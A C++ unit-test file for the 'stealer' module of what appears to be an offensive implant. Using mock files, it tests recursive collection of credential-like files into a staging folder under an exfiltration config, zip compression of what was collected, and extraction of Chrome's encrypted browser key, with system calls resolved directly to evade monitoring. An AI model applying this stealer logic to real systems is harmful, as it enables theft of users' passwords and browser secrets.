/*
 * This file provides unit tests for iterating through directories and stealing files of interest, 
 * as well as archive compression.
 */

#include "stealer.hpp"
#include <filesystem>
#include <fstream>
#include <vector>
#include "zip/zip.hpp"
#include <gtest/gtest.h>

namespace gk = gatekeeper;
gk::ssn_table g_stealer_test_ssn_table(gk::create_ssn_table_pic);

class StealerTests : public ::testing::Test {
protected:
    HMODULE h_ntdll = LoadLibraryW(L"ntdll.dll");
    func_pointers mock_fp = {
        NULL,
        NULL,
        NULL,
        NULL,
        NULL,
        LoadLibraryW,
        GetLastError,
        NULL, // ZwCreateFile
        NULL, // ZwClose
        NULL, // ZwFlushBuffersFile
        NULL, // ZwQueryInformationFile
        NULL, // ZwSetInformationFile
        reinterpret_cast<RtlNtStatusToDosError_t>(GetProcAddress(h_ntdll, "RtlNtStatusToDosError")),
        _vsnprintf,
        _snprintf,
        NULL,
        HeapAlloc,
        HeapCreate,
        HeapDestroy,
        HeapFree,
        NULL, // ZwWriteFile
        NULL,
        GetCursorPos,
        NULL, // ZwDelayExecution
        reinterpret_cast<RtlGetCurrentDirectory_U_t>(GetProcAddress(h_ntdll, "RtlGetCurrentDirectory_U")),
        ExpandEnvironmentStringsW,
        NULL, // ZwQueryDirectoryFile
        NULL, // ZwReadFile
        NULL, // ZwAllocateVirtualMemory
        NULL, // ZwFreeVirtualMemory
        NULL, // ZwDeleteFile
        NULL, // ZwQuerySystemTime
        FileTimeToDosDateTime,
    };
    std::filesystem::path curr = std::filesystem::current_path();
    std::filesystem::path search_dir = curr / "teststealermock" / "search";
    std::wstring search_dir_wstr = search_dir.wstring();
    LPCWSTR base_test_dir = L"teststealermock";
    LPCWSTR mock_search_dir = search_dir_wstr.c_str();
    LPCWSTR mock_staging_dir = L"teststealermock\\staged";
    std::string small_data = "hello world";
    std::string large_data = "Lorem ipsum dolor sit amet, consectetur adipiscing elit";
    stealer_context ctx;
    steal_task_context task_ctx;

    std::vector<std::string> in_scope_files = {
        "teststealermock\\search\\test.json",
        "teststealermock\\search\\test.txt",
        "teststealermock\\search\\a1\\creds.yml",
        "teststealermock\\search\\a1\\a1.json",
        "teststealermock\\search\\a1\\a2\\passwords.txt",
        "teststealermock\\search\\a1\\a2\\passwords",
        "teststealermock\\search\\a1\\a2\\mypasswords",
        "teststealermock\\search\\a1\\a2\\a3\\test.mp3",
        "teststealermock\\search\\a1\\a2\\a3\\adminpasswords.json",
        "teststealermock\\search\\a1\\a2\\a3\\a4\\passwords4.txt",
        "teststealermock\\search\\a1\\a2\\a3\\a4\\creds.txt",
        "teststealermock\\search\\a1\\b2\\creds.json",
        "teststealermock\\search\\a1\\b2\\config.json",
        "teststealermock\\search\\b1\\sample.mock.db",
        "teststealermock\\search\\b1\\sample.mock2.db",
        "teststealermock\\search\\b1\\a2\\settings.yml",
        "teststealermock\\search\\b1\\b2\\passwords.docx",
        "teststealermock\\search\\b1\\b2\\azurecreds.json"
    };
    std::vector<std::string> always_out_of_scope_files = {
        "big.json",
        "passwordsbig.txt",
    };

    void create_test_file(std::filesystem::path file_path, const char* data) {
        std::ofstream fs_out;
        fs_out.open(file_path, std::ios::binary);
        ASSERT_TRUE(fs_out.is_open());
        fs_out.write(data, strlen(data));
        fs_out.close();
    }

    void compare_file_contents(std::filesystem::path src, std::vector<char> v_want) {
        std::basic_ifstream<char> file { src, std::ios::binary };

        // ~basic_ifstream() closes the file handle
        std::vector<char> v_contents = std::vector<char> {
            std::istreambuf_iterator<char>{file},
            std::istreambuf_iterator<char>()
        };

        ASSERT_EQ(v_contents, v_want);
    }

    void compare_file_contents(std::filesystem::path src, std::string want) {
        std::vector<char> v_want(want.begin(), want.end());
        compare_file_contents(src, v_want);
    }

    void compare_files(std::filesystem::path a, std::filesystem::path b) {
        std::basic_ifstream<char> if_b { b, std::ios::binary };

        // ~basic_ifstream() closes the file handle
        std::vector<char> v_contents_b = std::vector<char> {
            std::istreambuf_iterator<char>{if_b},
            std::istreambuf_iterator<char>()
        };

        compare_file_contents(a, v_contents_b);
    }

    // Unzips archive 
    void unzip_archive(std::filesystem::path archive_path, std::filesystem::path unzip_dest) {
        int arg = 2;
        std::string zip_path = std::filesystem::absolute(archive_path).string();
        std::string dest_dir = std::filesystem::absolute(unzip_dest).string();
        std::filesystem::create_directory(dest_dir);
        ASSERT_EQ(0, zip_extract(zip_path.c_str(), dest_dir.c_str(), nullptr, &arg));
        ASSERT_TRUE(std::filesystem::exists(unzip_dest));
    }

    void resolve_functions() {
        if (!g_stealer_test_ssn_table) {
            GTEST_SKIP() 
                << "[Gatekeeper] - Failed to populate SSN table: 0x" 
                << std::hex << g_stealer_test_ssn_table.error();
        }
        gk::initalize_syscall_stub(gk::direct_syscall_pic);
        mock_fp.fp_ZwCreateFile = g_stealer_test_ssn_table["ZwCreateFile"];
        ASSERT_TRUE(static_cast<bool>(mock_fp.fp_ZwCreateFile)) 
            << "[Gatekeeper] - ZwCreateFile not found in SSN table";
        
        mock_fp.fp_ZwClose = g_stealer_test_ssn_table["ZwClose"];
        ASSERT_TRUE(static_cast<bool>(mock_fp.fp_ZwClose)) 
            << "[Gatekeeper] - ZwClose not found in SSN table";
        
        mock_fp.fp_ZwFlushBuffersFile = g_stealer_test_ssn_table["ZwFlushBuffersFile"];
        ASSERT_TRUE(static_cast<bool>(mock_fp.fp_ZwFlushBuffersFile)) 
            << "[Gatekeeper] - ZwFlushBuffersFile not found in SSN table";

        mock_fp.fp_ZwQueryInformationFile = g_stealer_test_ssn_table["ZwQueryInformationFile"];
        ASSERT_TRUE(static_cast<bool>(mock_fp.fp_ZwQueryInformationFile)) 
            << "[Gatekeeper] - ZwQueryInformationFile not found in SSN table";
        
        mock_fp.fp_ZwSetInformationFile = g_stealer_test_ssn_table["ZwSetInformationFile"];
        ASSERT_TRUE(static_cast<bool>(mock_fp.fp_ZwSetInformationFile)) 
            << "[Gatekeeper] - ZwSetInformationFile not found in SSN table";
        
        mock_fp.fp_ZwWriteFile = g_stealer_test_ssn_table["ZwWriteFile"];
        ASSERT_TRUE(static_cast<bool>(mock_fp.fp_ZwWriteFile)) 
            << "[Gatekeeper] - ZwWriteFile not found in SSN table";

        mock_fp.fp_ZwDelayExecution = g_stealer_test_ssn_table["ZwDelayExecution"];
        ASSERT_TRUE(static_cast<bool>(mock_fp.fp_ZwDelayExecution)) 
            << "[Gatekeeper] - ZwDelayExecution not found in SSN table";
        
        mock_fp.fp_ZwQueryDirectoryFile = g_stealer_test_ssn_table["ZwQueryDirectoryFile"];
        ASSERT_TRUE(static_cast<bool>(mock_fp.fp_ZwQueryDirectoryFile)) 
            << "[Gatekeeper] - ZwQueryDirectoryFile not found in SSN table";

        mock_fp.fp_ZwReadFile = g_stealer_test_ssn_table["ZwReadFile"];
        ASSERT_TRUE(static_cast<bool>(mock_fp.fp_ZwReadFile)) 
            << "[Gatekeeper] - ZwReadFile not found in SSN table";
        
        mock_fp.fp_ZwAllocateVirtualMemory = g_stealer_test_ssn_table["ZwAllocateVirtualMemory"];
        ASSERT_TRUE(static_cast<bool>(mock_fp.fp_ZwAllocateVirtualMemory)) 
            << "[Gatekeeper] - ZwAllocateVirtualMemory not found in SSN table";
        
        mock_fp.fp_ZwFreeVirtualMemory = g_stealer_test_ssn_table["ZwFreeVirtualMemory"];
        ASSERT_TRUE(static_cast<bool>(mock_fp.fp_ZwFreeVirtualMemory)) 
            << "[Gatekeeper] - ZwFreeVirtualMemory not found in SSN table";

        mock_fp.fp_ZwDeleteFile = g_stealer_test_ssn_table["ZwDeleteFile"];
        ASSERT_TRUE(static_cast<bool>(mock_fp.fp_ZwDeleteFile)) 
            << "[Gatekeeper] - ZwDeleteFile not found in SSN table";

        mock_fp.fp_ZwQuerySystemTime = g_stealer_test_ssn_table["ZwQuerySystemTime"];
        ASSERT_TRUE(static_cast<bool>(mock_fp.fp_ZwQuerySystemTime)) 
            << "[Gatekeeper] - ZwQuerySystemTime not found in SSN table";
    }

    virtual void SetUp() {
        BOOL wow;
        IsWow64Process(GetCurrentProcess(), &wow);
        if (!wow) {
            GTEST_SKIP() << "[Gatekeeper StealerTest] - Tests must be run from WOW64 process";
        }

        resolve_functions();

        /*
            base_dir
                \a1
                    \a2
                        \a3
                            \a4 // out of scope
                    \b2
                \b1
                    \a2
                    \b2
         */

        // Set up files and directories
        std::filesystem::remove_all(base_test_dir);
        std::vector<std::filesystem::path> directories = {
            L"teststealermock\\search",
            L"teststealermock\\search\\a1",
            L"teststealermock\\search\\a1\\a2",
            L"teststealermock\\search\\a1\\a2\\a3",
            L"teststealermock\\search\\a1\\a2\\a3\\a4",
            L"teststealermock\\search\\a1\\b2",
            L"teststealermock\\search\\b1",
            L"teststealermock\\search\\b1\\a2",
            L"teststealermock\\search\\b1\\b2"
        };
        int i = 0;
        for (auto& dir : directories) {
            std::filesystem::create_directories(dir);
            for (auto& file_to_create: always_out_of_scope_files) {
                auto path = dir / file_to_create;
                create_test_file(path, large_data.c_str());
            }
        }
        for (auto& file_to_create: in_scope_files) {
            create_test_file(file_to_create, small_data.c_str());
        }

        memset(&task_ctx, 0, sizeof(task_ctx));
        memset(&ctx, 0, sizeof(ctx));
        ctx.fp = mock_fp;
        ctx.p_task_ctx = &task_ctx;
        ASSERT_EQ(ERROR_SUCCESS, GetCurrNtDir(&mock_fp, ctx.nt_curr_dir, sizeof(ctx.nt_curr_dir) / sizeof(wchar_t)));
        ctx.copy_buf = malloc(COPY_FILE_BUF_SIZE);
        ASSERT_TRUE(ctx.copy_buf != NULL);
        ctx.copy_buf_size = COPY_FILE_BUF_SIZE;
    }

    virtual void TearDown() {
        std::filesystem::remove_all(base_test_dir);
        if (ctx.copy_buf != NULL) {
            free(ctx.copy_buf);
        }
    }
};

TEST_F(StealerTests, TestCollectFilesCatchAll) {
    exfil_config cfg;
    memset(&cfg, 0, sizeof(cfg));
    cfg.type = 0;
    wcscpy(cfg.search_path, mock_search_dir);
    cfg.num_search_terms = 1;
    wcscpy(cfg.search_terms[0], L"*");
    wcscpy(cfg.dest_path, mock_staging_dir);
    cfg.depth = 3;
    cfg.max_file_size = 20;

    std::vector<std::string> in_scope_for_test = {
        "test.json",
        "test.txt",
        "creds.yml",
        "a1.json",
        "passwords.txt",
        "passwords",
        "mypasswords",
        "test.mp3",
        "adminpasswords.json",
        "creds.json",
        "config.json",
        "sample.mock.db",
        "sample.mock2.db",
        "settings.yml",
        "passwords.docx",
        "azurecreds.json"
    };

    std::vector<std::string> out_of_scope_for_test = {
        "passwords4.txt",
        "creds.txt"
    };

    DWORD num_collected = 0;
    EXPECT_EQ(ERROR_SUCCESS, SetTaskContext(&ctx, &cfg));
    EXPECT_EQ(ERROR_SUCCESS, CollectFiles(&ctx, &cfg, &num_collected, true));
    EXPECT_TRUE(std::filesystem::is_directory(mock_staging_dir));
    EXPECT_EQ(num_collected, in_scope_for_test.size());

    for (auto& out_of_scope : always_out_of_scope_files) {
        EXPECT_FALSE(std::filesystem::exists(std::filesystem::path(mock_staging_dir) / out_of_scope));
    }

    for (auto& out_of_scope : out_of_scope_for_test) {
        EXPECT_FALSE(std::filesystem::exists(std::filesystem::path(mock_staging_dir) / out_of_scope));
    }

    for (auto& in_scope : in_scope_for_test) {
        auto want_path = std::filesystem::path(mock_staging_dir) / std::filesystem::path(in_scope).filename();
        compare_file_contents(want_path, small_data);
    }
}

TEST_F(StealerTests, TestCollectFilesNoRecursion) {
    exfil_config cfg;
    memset(&cfg, 0, sizeof(cfg));
    cfg.type = 0;
    wcscpy(cfg.search_path, mock_search_dir);
    cfg.num_search_terms = 1;
    wcscpy(cfg.search_terms[0], L"*");
    wcscpy(cfg.dest_path, mock_staging_dir);
    cfg.depth = 0;
    cfg.max_file_size = 20;

    std::vector<std::string> in_scope_for_test = {
        "test.json",
        "test.txt"
    };

    std::vector<std::string> out_of_scope_for_test = {
        "passwords4.txt",
        "creds.txt",
        "creds.yml",
        "a1.json",
        "passwords.txt",
        "passwords",
        "mypasswords",
        "test.mp3",
        "adminpasswords.json",
        "creds.json",
        "config.json",
        "sample.mock.db",
        "sample.mock2.db",
        "settings.yml",
        "passwords.docx",
        "azurecreds.json"
    };

    DWORD num_collected = 0;
    EXPECT_EQ(ERROR_SUCCESS, SetTaskContext(&ctx, &cfg));
    EXPECT_EQ(ERROR_SUCCESS, CollectFiles(&ctx, &cfg, &num_collected, true));
    EXPECT_TRUE(std::filesystem::is_directory(mock_staging_dir));
    EXPECT_EQ(num_collected, in_scope_for_test.size());

    for (auto& out_of_scope : always_out_of_scope_files) {
        EXPECT_FALSE(std::filesystem::exists(std::filesystem::path(mock_staging_dir) / out_of_scope));
    }

    for (auto& out_of_scope : out_of_scope_for_test) {
        EXPECT_FALSE(std::filesystem::exists(std::filesystem::path(mock_staging_dir) / out_of_scope));
    }

    for (auto& in_scope : in_scope_for_test) {
        auto want_path = std::filesystem::path(mock_staging_dir) / std::filesystem::path(in_scope).filename();
        compare_file_contents(want_path, small_data);
    }
}

TEST_F(StealerTests, TestCollectFilesSubstrAndFilenames) {
    exfil_config cfg;
    memset(&cfg, 0, sizeof(cfg));
    cfg.type = 0;
    wcscpy(cfg.search_path, mock_search_dir);
    cfg.num_search_terms = 4;
    wcscpy(cfg.search_terms[0], L"creds.json");
    wcscpy(cfg.search_terms[1], L"test.txt");
    wcscpy(cfg.search_terms[2], L"admin");
    wcscpy(cfg.search_terms[3], L"mock");
    wcscpy(cfg.dest_path, mock_staging_dir);
    cfg.depth = 3;
    cfg.max_file_size = 20;

    std::vector<std::string> in_scope_for_test = {
        "test.txt",
        "adminpasswords.json",
        "sample.mock.db",
        "sample.mock2.db",
        "creds.json"
    };

    std::vector<std::string> out_of_scope_for_test = {
        "passwords4.txt",
        "creds.txt",
        "test.json",
        "creds.yml",
        "a1.json",
        "passwords.txt",
        "passwords",
        "mypasswords",
        "test.mp3",
        "config.json",
        "settings.yml",
        "passwords.docx",
        "azurecreds.json"
    };

    DWORD num_collected = 0;
    EXPECT_EQ(ERROR_SUCCESS, SetTaskContext(&ctx, &cfg));
    EXPECT_EQ(ERROR_SUCCESS, CollectFiles(&ctx, &cfg, &num_collected, true));
    EXPECT_TRUE(std::filesystem::is_directory(mock_staging_dir));
    EXPECT_EQ(num_collected, in_scope_for_test.size());

    for (auto& out_of_scope : always_out_of_scope_files) {
        EXPECT_FALSE(std::filesystem::exists(std::filesystem::path(mock_staging_dir) / out_of_scope));
    }

    for (auto& out_of_scope : out_of_scope_for_test) {
        EXPECT_FALSE(std::filesystem::exists(std::filesystem::path(mock_staging_dir) / out_of_scope));
    }

    for (auto& in_scope : in_scope_for_test) {
        auto want_path = std::filesystem::path(mock_staging_dir) / std::filesystem::path(in_scope).filename();
        compare_file_contents(want_path, small_data);
    }
}

TEST_F(StealerTests, TestCollectFilesWildcards) {
    exfil_config cfg;
    memset(&cfg, 0, sizeof(cfg));
    cfg.type = 0;
    wcscpy(cfg.search_path, mock_search_dir);
    cfg.num_search_terms = 3;
    wcscpy(cfg.search_terms[0], L"sample.*.db");
    wcscpy(cfg.search_terms[1], L"test*");
    wcscpy(cfg.search_terms[2], L"*.docx");
    wcscpy(cfg.dest_path, mock_staging_dir);
    cfg.depth = 3;
    cfg.max_file_size = 20;

    std::vector<std::string> in_scope_for_test = {
        "test.json",
        "test.txt",
        "test.mp3",
        "sample.mock.db",
        "sample.mock2.db",
        "passwords.docx"
    };

    std::vector<std::string> out_of_scope_for_test = {
        "creds.yml",
        "a1.json",
        "passwords.txt",
        "passwords",
        "adminpasswords.json",
        "azurecreds.json"
        "settings.yml",
        "creds.json",
        "config.json",
        "mypasswords",
        "passwords4.txt",
        "creds.txt"
    };

    DWORD num_collected = 0;
    EXPECT_EQ(ERROR_SUCCESS, SetTaskContext(&ctx, &cfg));
    EXPECT_EQ(ERROR_SUCCESS, CollectFiles(&ctx, &cfg, &num_collected, true));
    EXPECT_TRUE(std::filesystem::is_directory(mock_staging_dir));
    EXPECT_EQ(num_collected, in_scope_for_test.size());

    for (auto& out_of_scope : always_out_of_scope_files) {
        EXPECT_FALSE(std::filesystem::exists(std::filesystem::path(mock_staging_dir) / out_of_scope));
    }

    for (auto& out_of_scope : out_of_scope_for_test) {
        EXPECT_FALSE(std::filesystem::exists(std::filesystem::path(mock_staging_dir) / out_of_scope));
    }

    for (auto& in_scope : in_scope_for_test) {
        auto want_path = std::filesystem::path(mock_staging_dir) / std::filesystem::path(in_scope).filename();
        compare_file_contents(want_path, small_data);
    }
}

TEST_F(StealerTests, TestCompressToArchive) {
    // Create zip with directories and small/large files
    int num_kb_blocks_large = 20*1024;
    char binary_block[1024];
    char ascii_block[1024];
    memset(binary_block, 12, sizeof(binary_block));
    std::filesystem::path dir_to_zip = std::filesystem::path(base_test_dir) / "ziptest";
    std::filesystem::path sub_dir = dir_to_zip / "outofscope";
    std::filesystem::path dest_zip_path = std::filesystem::path(base_test_dir) / "destarchive.zip";
    std::filesystem::path unzip_dest = std::filesystem::path(base_test_dir) / "destarchive";
    std::filesystem::create_directories(sub_dir);

    // Create large file
    std::filesystem::path large_file_path = dir_to_zip / "large.txt";
    FILE* p_file = fopen(large_file_path.string().c_str(), "w");
    for (int i = 0; i < num_kb_blocks_large; i++) {
        ASSERT_EQ(sizeof(binary_block), fwrite(binary_block, 1, sizeof(binary_block), p_file));
    }
    fclose(p_file);
    
    // Create out of scope file
    std::filesystem::path out_of_scope_file_path = sub_dir / "oos.txt";
    p_file = fopen(out_of_scope_file_path.string().c_str(), "w");
    for (int i = 0; i < num_kb_blocks_large; i++) {
        ASSERT_EQ(sizeof(binary_block), fwrite(binary_block, 1, sizeof(binary_block), p_file));
    }
    fclose(p_file);

    // Create small files
    std::vector<std::string> small_file_names = {
        "a.txt",
        "b.json",
        "testing.yml",
        "config"
    };
    for (auto& file_name: small_file_names) {
        memset(ascii_block, file_name.c_str()[0], sizeof(ascii_block));
        std::filesystem::path file_path = dir_to_zip / file_name;
        p_file = fopen(file_path.string().c_str(), "w");
        ASSERT_EQ(sizeof(ascii_block), fwrite(ascii_block, 1, sizeof(ascii_block), p_file));
        fclose(p_file);
    }

    // Compress directory
    std::filesystem::path dir_to_zip_full_path = curr / dir_to_zip;
    std::wstring dir_to_zip_nt_path = L"\\??\\" + dir_to_zip_full_path.wstring();
    std::filesystem::path dest_zip_full_path = curr / dest_zip_path;
    std::wstring dest_zip_nt_path = L"\\??\\" + dest_zip_full_path.wstring();
    ASSERT_EQ(ERROR_SUCCESS, CompressToArchive(&ctx, dir_to_zip_nt_path.c_str(), dest_zip_nt_path.c_str()));

    // Verify zip exists
    ASSERT_TRUE(std::filesystem::exists(dest_zip_path));

    // Extract zip and verify contents
    unzip_archive(dest_zip_path, unzip_dest);
    ASSERT_TRUE(std::filesystem::exists(unzip_dest));
    std::filesystem::path large_unzipped_path = unzip_dest / "large.txt";
    EXPECT_TRUE(std::filesystem::exists(large_unzipped_path));
    compare_files(large_unzipped_path, large_file_path);
    for (auto& file_name: small_file_names) {
        std::filesystem::path original_path = dir_to_zip / file_name;
        std::filesystem::path extracted_path = unzip_dest / file_name;
        compare_files(extracted_path, original_path);
    }
    std::filesystem::path out_of_scope_unzipped = unzip_dest / "outofscope";
    EXPECT_FALSE(std::filesystem::exists(out_of_scope_unzipped));
}

TEST(StealerUtilTests, TestParseChromeKey) {
    std::string json_str = R"({
        "some": "stuff",
        "os_crypt": {
            "app_bound_encrypted_key": "mockdata",
            "audit_enabled": true,
            "encrypted_key": "mockencryptedkey"
        },
        "other": "stuff"
    })";
    char buf[512];
    memset(buf, 0, sizeof(buf));
    EXPECT_EQ(ParseChromeKey(json_str.c_str(), buf), ERROR_SUCCESS);
    EXPECT_STREQ(buf, "mockencryptedkey");

    std::string json_str2 = R"({
        "some":"stuff","os_crypt": {"app_bound_encrypted_key":"mockdata","audit_enabled":true,"encrypted_key":"anothermockencryptedkey"},"other":"stuff"
    })";
    memset(buf, 0, sizeof(buf));
    EXPECT_EQ(ParseChromeKey(json_str2.c_str(), buf), ERROR_SUCCESS);
    EXPECT_STREQ(buf, "anothermockencryptedkey");
}